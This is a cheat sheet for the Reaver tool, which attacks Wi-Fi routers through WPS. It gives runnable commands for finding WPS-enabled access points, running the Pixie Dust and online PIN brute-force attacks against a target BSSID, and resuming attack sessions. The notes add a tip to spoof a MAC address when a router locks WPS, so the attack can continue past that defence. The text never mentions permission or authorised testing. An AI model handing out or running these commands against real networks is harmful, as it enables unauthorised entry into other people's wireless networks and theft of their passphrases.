# Introduction
+ Reaver performs brute-force attacks against WPS registrar PINs to recover WPA/WPA2 passphrases from vulnerable routers.
+ Includes the `wash` subcommand to detect WPS-enabled access points and check if they are locked.
+ Supports the Pixie Dust attack (offline PIN extraction) by invoking pixiewps, which can crack a PIN in seconds.
+ Keeps a session file per AP so attacks can be paused and resumed.

# Commands
1. **Show nearby WPS-enabled access points:**
```bash
$ sudo wash -i wlan0mon
```
+ Requires a monitor-mode interface (`airmon-ng start wlan0` creates wlan0mon).

2. **Run Pixie Dust attack against a specific AP:**
```bash
$ sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -K 1
```
+ `-K 1` calls pixiewps for the offline pixie-dust exploit; works only on vulnerable firmware.

3. **Run the classic online WPS PIN brute-force attack:**
```bash
$ sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv
```
+ Can take many hours; the AP may rate-limit or lock WPS.

4. **Resume a previous session or supply a known PIN:**
```bash
$ sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -s /etc/reaver/reaver.db
$ sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -p 12345670
```

## Options
+ *-b*           : target AP's BSSID (MAC address)
+ *-i*           : monitor-mode interface to use
+ *-K*           : run pixie dust attack (1 = attack once and exit)
+ *-p*           : set the known/current WPS PIN
+ *-vv*          : verbose output (show every M5/M7 message)
+ *--dh-small*   : use small Diffie-Hellman keys, speeds attacks on some APs and fixes certain bugs
+ *-s*           : session file to save/fetch attack state
+ *-c*           : lock on a specific channel ( speeds association)

# Notes
+ On Kali: `apt install reaver` (includes wash and pixiewps support).
+ On Arch: `pacman -S reaver`; wash is included in the same package.
+ Always put the card in monitor mode first and keep it on the AP's channel for reliable results.
+ If the AP starts ignoring you (locked state), wait or spoof your MAC with macchanger and retry.
+ Combine with `wash -i wlan0mon -s` (survey scan) to check WPS lock status across channels.
